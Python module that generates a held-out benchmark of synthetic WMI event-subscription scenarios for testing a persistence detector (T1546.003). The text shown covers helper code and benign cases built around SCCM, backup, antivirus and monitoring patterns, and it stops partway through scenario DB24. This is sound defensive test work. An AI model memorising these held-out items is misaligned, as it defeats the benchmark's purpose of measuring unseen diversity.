"""Held-out diversity benchmark catalogue for T1546.003.

This module builds a separate 60-scenario benchmark (30 benign, 30 malicious)
to stress-test structural, semantic, telemetry-availability, and principal
diversity without modifying or tuning against the primary 40-scenario set in
``data/scenarios``.

Safety invariants:
* All payloads are inert strings (marker text ``NT230-D12-MARKER`` or
  RFC 5737 TEST-NET-2 URL ``http://198.51.100.23/...`` or ``example.invalid``).
* Nothing is executed; this module only serialises telemetry artefacts.
* Timestamps, hosts, SIDs, and RecordIds are deterministic and lab-synthetic.

Usage:
    python3 -m simulator.diversity_scenarios --out data/diversity
"""

from __future__ import annotations

import argparse
import csv
import json
import shutil
from pathlib import Path
from typing import Any

from .scenario_catalog import (
    ENCODED_PAYLOAD,
    SID_ADMINS,
    SID_STUDENT,
    SID_SYSTEM,
    USER_STUDENT,
    USER_SYSTEM,
    cim_escape,
    sid_to_bytes,
)

HOST_WIN10 = {
    "hostname": "NT230-LAB-W10",
    "os": "Windows 10 22H2 (19045)",
    "vm": True,
}
HOST_WIN11 = {
    "hostname": "NT230-LAB-W11",
    "os": "Windows 11 23H2 (22631)",
    "vm": True,
}
HOST_SRV22 = {
    "hostname": "NT230-LAB-SRV",
    "os": "Windows Server 2022 (20348)",
    "vm": True,
}

SID_LOCAL_SERVICE = "S-1-5-19"
USER_LOCAL_SERVICE = "NT AUTHORITY\\LOCAL SERVICE"

SID_NETWORK_SERVICE = "S-1-5-20"
USER_NETWORK_SERVICE = "NT AUTHORITY\\NETWORK SERVICE"

USER_ADMINS = "BUILTIN\\Administrators"

SID_HELPDESK = "S-1-5-21-1004336348-1177238915-682003330-1002"
USER_HELPDESK = "NT230LAB\\helpdesk"

SID_SVC_MON = "S-1-5-21-1004336348-1177238915-682003330-1105"
USER_SVC_MON = "NT230LAB\\svc_monitoring"

SID_DOMAIN_ADMIN = "S-1-5-21-1004336348-1177238915-682003330-500"
USER_DOMAIN_ADMIN = "NT230LAB\\Administrator"

MARKER_TEXT = "NT230-D12-MARKER"
TEST_NET_URL = "http://198.51.100.23"

# UTF-16LE base64 of: Write-Output 'NT230-D12-MARKER'
BASE64_MARKER_ONLY = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAE4AVAAyADMAMAAtAEQAMQAyAC0ATQBBAFIASwBFAFIAIgA="


def _sid_literal(sid: str) -> str:
    return "{" + ", ".join(str(item) for item in sid_to_bytes(sid)) + "}"


def _scope_for(
    filters: list[dict[str, Any]],
    consumers: list[dict[str, Any]],
    bindings: list[dict[str, Any]],
) -> list[str]:
    scopes: set[str] = set()
    for item in filters + consumers:
        scopes.add(str(item.get("namespace") or "root\\subscription"))
    for item in bindings:
        scopes.add(str(item.get("filter_namespace") or "root\\subscription"))
        scopes.add(str(item.get("consumer_namespace") or "root\\subscription"))
    return sorted(scopes) if scopes else ["root\\subscription"]


def _filter_obj(
    name: str,
    query: str,
    *,
    event_namespace: str = "root\\cimv2",
    namespace: str = "root\\subscription",
    creator_sid: str = SID_SYSTEM,
    creator_user: str = USER_SYSTEM,
    query_language: str = "WQL",
) -> dict[str, Any]:
    return {
        "name": name,
        "namespace": namespace,
        "event_namespace": event_namespace,
        "query": query,
        "query_language": query_language,
        "creator_sid": creator_sid,
        "creator_user": creator_user,
    }


def _consumer_obj(
    name: str,
    klass: str,
    properties: dict[str, str],
    *,
    namespace: str = "root\\subscription",
    creator_sid: str = SID_SYSTEM,
    creator_user: str = USER_SYSTEM,
) -> dict[str, Any]:
    return {
        "name": name,
        "namespace": namespace,
        "class": klass,
        "properties": dict(properties),
        "creator_sid": creator_sid,
        "creator_user": creator_user,
    }


def _binding_obj(
    filter_name: str,
    consumer_name: str,
    *,
    filter_namespace: str = "root\\subscription",
    consumer_namespace: str | None = None,
    creator_sid: str = SID_SYSTEM,
) -> dict[str, Any]:
    return {
        "filter_name": filter_name,
        "filter_namespace": filter_namespace,
        "consumer_name": consumer_name,
        "consumer_namespace": consumer_namespace or filter_namespace,
        "creator_sid": creator_sid,
    }


def _event_5861(
    filt: dict[str, Any],
    cons: dict[str, Any],
    *,
    activation_user: str | None = None,
    time_created: str = "2026-11-20T09:00:00.0000000Z",
    record_id: int = 2001,
    computer: str = HOST_WIN10["hostname"],
) -> dict[str, Any]:
    binding_ns = str(filt.get("namespace") or "root\\subscription")
    creator_sid = str(cons.get("creator_sid") or filt.get("creator_sid") or SID_SYSTEM)
    lines = [
        "Namespace = //./"
        + binding_ns.replace("\\", "/")
        + "; "
        + f"Eventfilter = {filt['name']} (refer to its activate eventid:5859); "
        + f"Consumer = {cons['class']}=\"{cons['name']}\"; PossibleCause = Binding EventFilter: ",
        "instance of __EventFilter",
        "{",
    ]
    if creator_sid:
        lines.append(f"\tCreatorSID = {_sid_literal(creator_sid)};")
    event_namespace = cim_escape(str(filt.get("event_namespace", "root\\cimv2")))
    lines.extend(
        [
            f"\tEventNamespace = \"{event_namespace}\";",
            f"\tName = \"{cim_escape(str(filt['name']))}\";",
            f"\tQuery = \"{cim_escape(str(filt['query']))}\";",
            f"\tQueryLanguage = \"{cim_escape(str(filt.get('query_language', 'WQL')))}\";",
            "};",
            "Perm. Consumer: ",
            f"instance of {cons['class']}",
            "{",
        ]
    )
    if creator_sid:
        lines.append(f"\tCreatorSID = {_sid_literal(creator_sid)};")
    lines.append(f"\tName = \"{cim_escape(str(cons['name']))}\";")
    for key, value in cons.get("properties", {}).items():
        if key in {"Name", "CreatorSID"}:
            continue
        lines.append(f'\t{key} = "{cim_escape(str(value))}";')
    lines.append("};")
    return {
        "EventId": 5861,
        "Channel": "Microsoft-Windows-WMI-Activity/Operational",
        "Provider": "Microsoft-Windows-WMI-Activity",
        "TimeCreated": time_created,
        "User": activation_user if activation_user is not None else str(cons.get("creator_user") or USER_SYSTEM),
        "Computer": computer,
        "RecordId": record_id,
        "Message": "\n".join(lines),
    }


def _bundle(
    *,
    scenario_id: str,
    label: int,
    variant: str,
    family: str,
    description: str,
    tags: list[str],
    filters: list[dict[str, Any]],
    consumers: list[dict[str, Any]],
    bindings: list[dict[str, Any]],
    events: list[dict[str, Any]],
    processes: list[dict[str, Any]] | None = None,
    host: dict[str, Any] | None = None,
    collected_at: str = "2026-11-20T09:05:00Z",
    provenance: str = "simulated-diversity",
) -> dict[str, Any]:
    host_obj = dict(host or HOST_WIN10)
    return {
        "scenario_id": scenario_id,
        "label": label,
        "category": "benign" if label == 0 else "malicious",
        "variant": variant,
        "family": family,
        "description": description,
        "provenance": provenance,
        "repository": {
            "schema_version": "1.0",
            "collected_at": collected_at,
            "host": host_obj,
            "scope": _scope_for(filters, consumers, bindings),
            "filters": filters,
            "consumers": consumers,
            "bindings": bindings,
        },
        "events": events,
        "processes": processes or [],
        "tags": tags,
    }


def _single_benign(
    scenario_id: str,
    variant: str,
    family: str,
    description: str,
    tags: list[str],
    *,
    filter_name: str,
    query: str,
    consumer_name: str,
    consumer_class: str,
    consumer_properties: dict[str, str],
    event_namespace: str = "root\\cimv2",
    filter_namespace: str = "root\\subscription",
    consumer_namespace: str | None = None,
    creator_sid: str = SID_SYSTEM,
    creator_user: str = USER_SYSTEM,
    activation_user: str | None = None,
    include_5861: bool = True,
    duplicate_5861: int = 1,
    include_repo: bool = True,
    processes: list[dict[str, Any]] | None = None,
    host: dict[str, Any] | None = None,
    provenance: str = "simulated-diversity",
) -> dict[str, Any]:
    host_obj = host or HOST_WIN10
    cons_ns = consumer_namespace or filter_namespace
    filt = _filter_obj(
        filter_name,
        query,
        event_namespace=event_namespace,
        namespace=filter_namespace,
        creator_sid=creator_sid,
        creator_user=creator_user,
    )
    cons = _consumer_obj(
        consumer_name,
        consumer_class,
        consumer_properties,
        namespace=cons_ns,
        creator_sid=creator_sid,
        creator_user=creator_user,
    )
    bind = _binding_obj(
        filter_name,
        consumer_name,
        filter_namespace=filter_namespace,
        consumer_namespace=cons_ns,
        creator_sid=creator_sid,
    )
    events: list[dict[str, Any]] = []
    if include_5861:
        for idx in range(duplicate_5861):
            events.append(
                _event_5861(
                    filt,
                    cons,
                    activation_user=activation_user,
                    time_created=f"2026-11-20T09:0{idx}:00.0000000Z",
                    record_id=2100 + idx,
                    computer=host_obj["hostname"],
                )
            )
    return _bundle(
        scenario_id=scenario_id,
        label=0,
        variant=variant,
        family=family,
        description=description,
        tags=tags,
        filters=[filt] if include_repo else [],
        consumers=[cons] if include_repo else [],
        bindings=[bind] if include_repo else [],
        events=events,
        processes=processes,
        host=host_obj,
        provenance=provenance,
    )


def _single_malicious(
    scenario_id: str,
    variant: str,
    family: str,
    description: str,
    tags: list[str],
    *,
    filter_name: str,
    query: str,
    consumer_name: str,
    consumer_class: str,
    consumer_properties: dict[str, str],
    event_namespace: str = "root\\cimv2",
    filter_namespace: str = "root\\subscription",
    consumer_namespace: str | None = None,
    creator_sid: str = SID_STUDENT,
    creator_user: str = USER_STUDENT,
    activation_user: str | None = None,
    include_5861: bool = True,
    duplicate_5861: int = 1,
    include_repo: bool = True,
    processes: list[dict[str, Any]] | None = None,
    host: dict[str, Any] | None = None,
    provenance: str = "simulated-diversity",
) -> dict[str, Any]:
    host_obj = host or HOST_WIN10
    cons_ns = consumer_namespace or filter_namespace
    filt = _filter_obj(
        filter_name,
        query,
        event_namespace=event_namespace,
        namespace=filter_namespace,
        creator_sid=creator_sid,
        creator_user=creator_user,
    )
    cons = _consumer_obj(
        consumer_name,
        consumer_class,
        consumer_properties,
        namespace=cons_ns,
        creator_sid=creator_sid,
        creator_user=creator_user,
    )
    bind = _binding_obj(
        filter_name,
        consumer_name,
        filter_namespace=filter_namespace,
        consumer_namespace=cons_ns,
        creator_sid=creator_sid,
    )
    events: list[dict[str, Any]] = []
    if include_5861:
        for idx in range(duplicate_5861):
            events.append(
                _event_5861(
                    filt,
                    cons,
                    activation_user=activation_user,
                    time_created=f"2026-11-20T09:1{idx}:00.0000000Z",
                    record_id=3100 + idx,
                    computer=host_obj["hostname"],
                )
            )
    return _bundle(
        scenario_id=scenario_id,
        label=1,
        variant=variant,
        family=family,
        description=description,
        tags=tags,
        filters=[filt] if include_repo else [],
        consumers=[cons] if include_repo else [],
        bindings=[bind] if include_repo else [],
        events=events,
        processes=processes,
        host=host_obj,
        provenance=provenance,
    )


def build_diversity_scenarios() -> list[dict[str, Any]]:
    """Build the 60-scenario held-out diversity benchmark (30 benign, 30 malicious)."""
    scenarios: list[dict[str, Any]] = []

    # ======================================================================
    # BENIGN SCENARIOS (DB01 - DB30)
    # ======================================================================

    # --- Allowlist & Baseline Variants (DB01 - DB03) ---
    scenarios.append(
        _single_benign(
            "DB01_builtin_scm_uppercase_query",
            "DB01",
            "allowlist-casing",
            "Built-in SCM Event Log subscription with uppercase WQL query; tests case-insensitive allowlist matching.",
            ["allowlist", "query-formatting", "baseline"],
            filter_name="SCM Event Log Filter",
            query="SELECT * FROM MSFT_SCMEventLogEvent",
            consumer_name="SCM Event Log Consumer",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "Category": "0",
                "EventType": "1",
                "NameOfUserSIDProperty": "sid",
                "SourceName": "Service Control Manager",
            },
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            host=HOST_WIN11,
            provenance="normalized-baseline",
        )
    )

    scenarios.append(
        _single_benign(
            "DB02_builtin_scm_duplicate_5861",
            "DB02",
            "duplicate-5861",
            "Built-in SCM Event Log subscription with 3 duplicate 5861 activation records across service restarts.",
            ["allowlist", "duplicate-5861", "baseline"],
            filter_name="SCM Event Log Filter",
            query="select * from MSFT_SCMEventLogEvent",
            consumer_name="SCM Event Log Consumer",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "Category": "0",
                "EventType": "1",
                "NameOfUserSIDProperty": "sid",
                "SourceName": "Service Control Manager",
            },
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            duplicate_5861=3,
            host=HOST_SRV22,
            provenance="normalized-baseline",
        )
    )

    scenarios.append(
        _single_benign(
            "DB03_builtin_scm_repo_only",
            "DB03",
            "repo-only",
            "Built-in SCM Event Log subscription present in repository with missing 5861 log (log rollover).",
            ["allowlist", "repo-only", "missing-5861"],
            filter_name="SCM Event Log Filter",
            query="select * from MSFT_SCMEventLogEvent",
            consumer_name="SCM Event Log Consumer",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "Category": "0",
                "EventType": "1",
                "NameOfUserSIDProperty": "sid",
                "SourceName": "Service Control Manager",
            },
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            include_5861=False,
            provenance="normalized-baseline",
        )
    )

    # --- Emulated SCCM / AV / Backup / Monitoring Patterns (DB04 - DB12) ---
    scenarios.append(
        _single_benign(
            "DB04_emulated_sccm_ccmeval",
            "DB04",
            "emulated-sccm",
            "Emulated (document-derived) SCCM client health evaluation running ccmeval.exe on a daily timer.",
            ["emulated-pattern", "doc-derived", "sccm", "commandline-consumer"],
            filter_name="SMS Client Health Evaluation",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'CCMClientEvalTimer'",
            consumer_name="SMS Client Health Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": r"C:\Windows\CCM\ccmeval.exe /quiet"},
            event_namespace="root\\default",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            host=HOST_WIN10,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB05_emulated_sccm_policy_ns",
            "DB05",
            "emulated-sccm",
            "Emulated (document-derived) ConfigMgr policy monitor stored in root\\ccm\\Policy using LogFileEventConsumer.",
            ["emulated-pattern", "doc-derived", "sccm", "custom-namespace"],
            filter_name="CCM Policy Agent Monitor",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 300 WHERE TargetInstance ISA 'CCM_Policy'",
            consumer_name="CCM Policy Agent Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\Windows\CCM\Logs\PolicyAgent.log",
                "Text": "CCM policy revision updated",
            },
            event_namespace="root\\ccm\\Policy",
            filter_namespace="root\\ccm\\Policy",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            host=HOST_WIN11,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB06_emulated_defender_av_health",
            "DB06",
            "emulated-av",
            "Emulated (document-derived) Windows Defender AV status audit querying root\\Microsoft\\Windows\\Defender.",
            ["emulated-pattern", "doc-derived", "av", "custom-event-namespace"],
            filter_name="Defender Signature Health Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'MSFT_MpComputerStatus'",
            consumer_name="Defender Health EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "SourceName": "NT230 AV Health",
                "EventType": "4",
                "Category": "0",
            },
            event_namespace="root\\Microsoft\\Windows\\Defender",
            creator_sid=SID_LOCAL_SERVICE,
            creator_user=USER_LOCAL_SERVICE,
            host=HOST_WIN11,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB07_emulated_av_quarantine_audit",
            "DB07",
            "emulated-av",
            "Emulated (document-derived) AV service state audit logging to ProgramData\\SecurityOps.",
            ["emulated-pattern", "doc-derived", "av", "hard-negative"],
            filter_name="Endpoint AV Service Monitor",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 120 WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Endpoint AV Service Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\SecurityOps\av-service.log",
                "Text": "AV service state change observed",
            },
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            host=HOST_WIN10,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB08_emulated_backup_wbadmin_cmd",
            "DB08",
            "emulated-backup",
            "Emulated (document-derived) Windows Server Backup scheduled command via wbadmin.exe with benign WmiPrvSE telemetry.",
            ["emulated-pattern", "doc-derived", "backup", "process-telemetry", "commandline-consumer"],
            filter_name="Server Backup Timer",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'WbadminNightlyTimer'",
            consumer_name="Server Backup Runner",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": r"wbadmin.exe start backup -backupTarget:E: -include:D: -quiet"
            },
            event_namespace="root\\default",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            processes=[
                {
                    "UtcTime": "2026-11-20T02:00:05Z",
                    "Image": r"C:\Windows\System32\wbadmin.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": r"wbadmin.exe start backup -backupTarget:E: -include:D: -quiet",
                    "User": USER_SYSTEM,
                }
            ],
            host=HOST_SRV22,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB09_emulated_backup_vss_audit",
            "DB09",
            "emulated-backup",
            "Emulated (document-derived) Volume Shadow Copy backup completion audit via NTEventLogEventConsumer.",
            ["emulated-pattern", "doc-derived", "backup", "eventlog-consumer"],
            filter_name="VSS Backup Completion Audit",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_ShadowCopy'",
            consumer_name="VSS Backup EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "SourceName": "NT230 Backup Agent",
                "EventType": "4",
                "Category": "1",
            },
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            host=HOST_SRV22,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB10_emulated_scom_perf_monitor",
            "DB10",
            "emulated-monitoring",
            "Emulated (document-derived) SCOM-style CPU threshold mailer under NETWORK SERVICE.",
            ["emulated-pattern", "doc-derived", "monitoring", "smtp-consumer"],
            filter_name="SCOM Processor Watermark",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 300 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_Processor'",
            consumer_name="SCOM Processor Mailer",
            consumer_class="SMTPEventConsumer",
            consumer_properties={
                "Subject": "Processor threshold alert on NT230-LAB-SRV",
                "Message": "Sustained CPU utilization exceeded ops threshold.",
                "ToLine": "scom-alerts@example.invalid",
            },
            creator_sid=SID_NETWORK_SERVICE,
            creator_user=USER_NETWORK_SERVICE,
            host=HOST_SRV22,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB11_emulated_scom_service_log",
            "DB11",
            "emulated-monitoring",
            "Emulated (document-derived) monitoring service account (svc_monitoring) logging Win32_Service state.",
            ["emulated-pattern", "doc-derived", "monitoring", "hard-negative", "non-system-principal"],
            filter_name="Ops Service Health Probe",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 300 WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Ops Service Health Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\Monitoring\service-health.log",
                "Text": "Service status sample collected",
            },
            creator_sid=SID_SVC_MON,
            creator_user=USER_SVC_MON,
            host=HOST_SRV22,
            provenance="emulated-from-documentation",
        )
    )

    scenarios.append(
        _single_benign(
            "DB12_emulated_inventory_wmi_ns",
            "DB12",
            "emulated-monitoring",
            "Emulated (document-derived) NIC link-state monitor in root\\WMI event namespace.",
            ["emulated-pattern", "doc-derived", "monitoring", "root-wmi-namespace"],
            filter_name="NIC Link State Monitor",
            query="SELECT * FROM MSNdis_StatusMediaConnect",
            consumer_name="NIC Link State Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\NetMon\link-state.log",
                "Text": "Network interface link-up detected",
            },
            event_namespace="root\\WMI",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            host=HOST_WIN11,
            provenance="emulated-from-documentation",
        )
    )

    # --- Structural Diversity - Benign (DB13 - DB19) ---
    # DB13: multi-consumer filter (1 filter -> 2 benign consumers)
    f_db13 = _filter_obj(
        "Disk Threshold Dual Audit",
        "SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
    )
    c_db13_a = _consumer_obj(
        "Disk Threshold Log",
        "LogFileEventConsumer",
        {
            "LogFilePath": r"C:\ProgramData\Capacity\disk.log",
            "Text": "LogicalDisk capacity sample",
        },
    )
    c_db13_b = _consumer_obj(
        "Disk Threshold EventLog",
        "NTEventLogEventConsumer",
        {"SourceName": "NT230 Capacity Audit", "EventType": "4", "Category": "0"},
    )
    scenarios.append(
        _bundle(
            scenario_id="DB13_multi_consumer_dual_audit",
            label=0,
            variant="DB13",
            family="multi-consumer-benign",
            description="Multi-consumer filter: one LogicalDisk filter bound to both LogFileEventConsumer and NTEventLogEventConsumer.",
            tags=["multi-consumer", "structural", "hard-negative"],
            filters=[f_db13],
            consumers=[c_db13_a, c_db13_b],
            bindings=[
                _binding_obj(f_db13["name"], c_db13_a["name"]),
                _binding_obj(f_db13["name"], c_db13_b["name"]),
            ],
            events=[
                _event_5861(f_db13, c_db13_a, record_id=2201, computer=HOST_WIN10["hostname"]),
                _event_5861(
                    f_db13,
                    c_db13_b,
                    time_created="2026-11-20T09:00:02.0000000Z",
                    record_id=2202,
                    computer=HOST_WIN10["hostname"],
                ),
            ],
        )
    )

    # DB14: multi-chain benign bundle (2 independent benign chains)
    f_db14_a = _filter_obj(
        "SCM Event Log Filter",
        "select * from MSFT_SCMEventLogEvent",
        creator_sid=SID_ADMINS,
        creator_user=USER_ADMINS,
    )
    c_db14_a = _consumer_obj(
        "SCM Event Log Consumer",
        "NTEventLogEventConsumer",
        {
            "Category": "0",
            "EventType": "1",
            "NameOfUserSIDProperty": "sid",
            "SourceName": "Service Control Manager",
        },
        creator_sid=SID_ADMINS,
        creator_user=USER_ADMINS,
    )
    f_db14_b = _filter_obj(
        "Storage Capacity Mailer Filter",
        "SELECT * FROM __InstanceModificationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
    )
    c_db14_b = _consumer_obj(
        "Storage Capacity Mailer",
        "SMTPEventConsumer",
        {
            "Subject": "Storage capacity notice",
            "Message": "Free space below 15% on volume",
            "ToLine": "storage-ops@example.invalid",
        },
    )
    scenarios.append(
        _bundle(
            scenario_id="DB14_multi_chain_benign_pair",
            label=0,
            variant="DB14",
            family="multi-chain-benign",
            description="Multi-chain bundle with two independent benign subscriptions (allowlisted SCM + capacity SMTP mailer).",
            tags=["multi-chain", "structural", "allowlist"],
            filters=[f_db14_a, f_db14_b],
            consumers=[c_db14_a, c_db14_b],
            bindings=[
                _binding_obj(f_db14_a["name"], c_db14_a["name"], creator_sid=SID_ADMINS),
                _binding_obj(f_db14_b["name"], c_db14_b["name"]),
            ],
            events=[
                _event_5861(f_db14_a, c_db14_a, record_id=2210, computer=HOST_SRV22["hostname"]),
                _event_5861(
                    f_db14_b,
                    c_db14_b,
                    time_created="2026-11-20T09:00:05.0000000Z",
                    record_id=2211,
                    computer=HOST_SRV22["hostname"],
                ),
            ],
            host=HOST_SRV22,
        )
    )

    # DB15: orphan filter (decommissioned)
    f_db15 = _filter_obj(
        "Legacy Disk Monitor Filter",
        "SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
        creator_sid=SID_ADMINS,
        creator_user=USER_ADMINS,
    )
    scenarios.append(
        _bundle(
            scenario_id="DB15_orphan_filter_decommissioned",
            label=0,
            variant="DB15",
            family="orphan-filter-benign",
            description="Leftover decommissioned benign LogicalDisk filter with no consumer or binding.",
            tags=["orphan-filter", "structural", "repo-only"],
            filters=[f_db15],
            consumers=[],
            bindings=[],
            events=[],
        )
    )

    # DB16: orphan consumer (decommissioned)
    c_db16 = _consumer_obj(
        "Legacy Capacity Log Consumer",
        "LogFileEventConsumer",
        {
            "LogFilePath": r"C:\ProgramData\Audit\legacy-capacity.log",
            "Text": "Capacity check",
        },
        creator_sid=SID_SYSTEM,
        creator_user=USER_SYSTEM,
    )
    scenarios.append(
        _bundle(
            scenario_id="DB16_orphan_consumer_decommissioned",
            label=0,
            variant="DB16",
            family="orphan-consumer-benign",
            description="Leftover decommissioned benign LogFileEventConsumer with no filter or binding.",
            tags=["orphan-consumer", "structural", "repo-only"],
            filters=[],
            consumers=[c_db16],
            bindings=[],
            events=[],
        )
    )

    # DB17: missing binding (staged benign filter + consumer)
    f_db17 = _filter_obj(
        "Staged Volume Audit Filter",
        "SELECT * FROM __InstanceModificationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
    )
    c_db17 = _consumer_obj(
        "Staged Volume Audit EventLog",
        "NTEventLogEventConsumer",
        {"SourceName": "NT230 Volume Audit", "EventType": "4", "Category": "0"},
    )
    scenarios.append(
        _bundle(
            scenario_id="DB17_missing_binding_staged_audit",
            label=0,
            variant="DB17",
            family="missing-binding-benign",
            description="Staged benign filter and NTEventLogEventConsumer with missing __FilterToConsumerBinding.",
            tags=["missing-binding", "structural", "repo-only"],
            filters=[f_db17],
            consumers=[c_db17],
            bindings=[],
            events=[],
        )
    )

    # DB18: dangling binding (binding references deleted consumer)
    f_db18 = _filter_obj(
        "Print Queue Audit Filter",
        "SELECT * FROM __InstanceCreationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_PrintJob'",
    )
    scenarios.append(
        _bundle(
            scenario_id="DB18_dangling_binding_missing_consumer",
            label=0,
            variant="DB18",
            family="dangling-binding-benign",
            description="Dangling binding left after administrator deleted the target LogFileEventConsumer.",
            tags=["dangling-binding", "structural", "repo-only"],
            filters=[f_db18],
            consumers=[],
            bindings=[_binding_obj(f_db18["name"], "Deleted Print Log Consumer")],
            events=[],
        )
    )

    # DB19: multi-consumer timer (benign LogFile + gpupdate CommandLine)
    f_db19 = _filter_obj(
        "Scheduled Policy Refresh Filter",
        "SELECT * FROM __TimerEvent WHERE TimerID = 'PolicyRefreshDualTimer'",
        event_namespace="root\\default",
    )
    c_db19_a = _consumer_obj(
        "Scheduled Policy Refresh Log",
        "LogFileEventConsumer",
        {
            "LogFilePath": r"C:\ProgramData\Policy\refresh.log",
            "Text": "Policy refresh triggered",
        },
    )
    c_db19_b = _consumer_obj(
        "Scheduled Policy Refresh Cmd",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": "gpupdate.exe /target:computer"},
    )
    scenarios.append(
        _bundle(
            scenario_id="DB19_multi_consumer_ops_timer",
            label=0,
            variant="DB19",
            family="multi-consumer-benign",
            description="Multi-consumer benign timer triggering both LogFileEventConsumer and gpupdate.exe.",
            tags=["multi-consumer", "structural", "hard-negative"],
            filters=[f_db19],
            consumers=[c_db19_a, c_db19_b],
            bindings=[
                _binding_obj(f_db19["name"], c_db19_a["name"]),
                _binding_obj(f_db19["name"], c_db19_b["name"]),
            ],
            events=[
                _event_5861(f_db19, c_db19_a, record_id=2250),
                _event_5861(
                    f_db19,
                    c_db19_b,
                    time_created="2026-11-20T09:00:03.0000000Z",
                    record_id=2251,
                ),
            ],
        )
    )

    # --- Trigger, Formatting, Telemetry & Principal Diversity - Benign (DB20 - DB30) ---
    scenarios.append(
        _single_benign(
            "DB20_event_only_fallback_audit",
            "DB20",
            "event-only",
            "Event-only fallback: repository lists are empty while 5861 captures benign disk audit activation.",
            ["event-only", "fallback", "eventlog-consumer"],
            filter_name="Disk Space Event Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
            consumer_name="Disk Space EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 Disk Audit", "EventType": "4", "Category": "0"},
            include_repo=False,
        )
    )

    scenarios.append(
        _single_benign(
            "DB21_repo_only_missing_5861_audit",
            "DB21",
            "repo-only",
            "Repo-only benign inventory subscription where WMI-Activity 5861 was cleared or not retained.",
            ["repo-only", "missing-5861", "hard-negative"],
            filter_name="Hardware Spec Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_ComputerSystem'",
            consumer_name="Hardware Spec Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\Inventory\hw.log",
                "Text": "ComputerSystem change logged",
            },
            include_5861=False,
        )
    )

    scenarios.append(
        _single_benign(
            "DB22_query_lowercase_multiline",
            "DB22",
            "query-formatting",
            "Benign audit using lowercase, multiline tabs, extra spaces, and double-quoted WQL literals.",
            ["query-formatting", "whitespace", "case-variation"],
            filter_name="Volume Free Space Check",
            query=(
                'select  *\n\tfrom  __instancemodificationevent\n\twithin   900\n'
                '\twhere  (targetinstance  isa  "win32_logicaldisk")'
            ),
            consumer_name="Volume Free Space EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 Volume Check", "EventType": "4", "Category": "0"},
        )
    )

    scenarios.append(
        _single_benign(
            "DB23_query_group_within",
            "DB23",
            "wql-group-within",
            "Benign print-spooler aggregation using WQL GROUP WITHIN 600 clause.",
            ["wql-variant", "group-within", "logfile-consumer"],
            filter_name="Print Job Summary",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_PrintJob' GROUP WITHIN 600",
            consumer_name="Print Job Summary Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\Printing\summary.log",
                "Text": "Print job batch recorded",
            },
        )
    )

    scenarios.append(
        _single_benign(
            "DB24_process_telemetry_benign_child",
            "DB24",
            "process-telemetry-benign",
            "Benign robocopy backup with WmiPrvSE.exe spawning robocopy.exe; R14 must ignore benign child process.",
            ["process-telemetry", "hard-negative", "commandline-consumer"],
